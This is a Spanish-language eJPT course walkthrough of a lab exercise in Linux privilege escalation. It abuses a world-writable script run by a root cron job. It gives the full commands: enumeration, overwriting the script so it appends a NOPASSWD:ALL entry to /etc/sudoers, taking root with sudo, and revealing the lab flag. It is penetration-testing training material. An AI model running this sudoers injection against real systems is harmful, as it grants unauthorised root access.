---
title: "Tareas programadas (Cron Jobs)"
aliases:
  - "Cron Jobs"
  - "Linux Cron Jobs Privilege Escalation"
course: eJPT
module: "Host & Network Penetration Testing — Linux Attacks"
type: lab
tags:
  - ine/ejpt/linux
  - tipo/lab
lang: es
---

# 🔬 Tareas programadas (Cron Jobs)

← [Inicio](../../../../README.md) / [eJPT](../../../README.md) / [Ataques basados en host](../../1-system-attack.md) / **Cron Jobs**

## Lab 1

> [!example] 🔬 [Cron Jobs Gone Wild II](https://www.attackdefense.com/challengedetails?cid=77)
> - Escalada de privilegios mediante **Cron Jobs**
> - Sesión ya iniciada como el usuario sin privilegios `student`

```bash
whoami
groups student
cat /etc/passwd
crontab -l
```

> [!note] Hallazgo
> El usuario `student` no tiene privilegios administrativos ni *cron jobs* programados.

![Verificación inicial del usuario student](assets/image-20230319190830023.png)

```bash
ls -l
	-rw------- 1 root root 26 Sep 23  2018 message
# "message" file has root permissions
```

### Identificación de Cron Jobs

- Busca todas las apariciones de la ruta o del archivo en el sistema:

```bash
find / -name message
    /home/student/message
	find: '/var/lib/apt/lists/partial': Permission denied
    [...]
    /tmp/message
```

```bash
grep -rnw /usr -e "/home/student/message"
	/usr/local/share/copy.sh:2:cp /home/student/message /tmp/message
```

- El archivo ha sido copiado dentro del directorio `/tmp`:

```bash
cat /tmp/message
	Hey!! you are not root :(
```

- Comprueba los permisos de `copy.sh`:

```bash
ls -al /usr/local/share/copy.sh
	-rwxrwxrwx 1 root root 74 Sep 23  2018 /usr/local/share/copy.sh
	
cat /usr/local/share/copy.sh
    #! /bin/bash
    cp /home/student/message /tmp/message
    chmod 644 /tmp/message
```

### Escalada de privilegios (Privesc)

- Todas las cuentas de usuario tienen permisos de lectura, escritura y ejecución sobre el script `copy.sh`.
- El script es modificable por el usuario `student`. Modifica el script para ejecutar un comando (por ejemplo, *añadir a **student** al archivo `sudoers`*):
  - Cuando el script se ejecute mediante el *cron job* de `root` (*cada 1 minuto en este laboratorio*), ejecutará los comandos con privilegios elevados.
  - No hay editores de texto disponibles en el laboratorio.

```bash
printf '#!/bin/bash\necho "student ALL=NOPASSWD:ALL" >> /etc/sudoers' > /usr/local/share/copy.sh

cat /usr/local/share/copy.sh
    #!/bin/bash
    echo "student ALL=NOPASSWD:ALL" >> /etc/sudoers
```

```bash
sudo -l

    User student may run the following commands on attackdefense:
        (root) NOPASSWD: /etc/init.d/cron
        (root) NOPASSWD: ALL
```

![sudo -l](assets/image-20230319192443704.png)

```bash
sudo su
whoami
	root
cd /root
cat flag
```

```bash
crontab -l
	*/01 * * * * sh /usr/local/share/copy.sh *
```

> [!success]- Revelar Flag 🚩
> `697914df7a07bb9b718c8ed258150164`
>
> ![Captura de la flag](assets/image-20230319192539065.png)

------
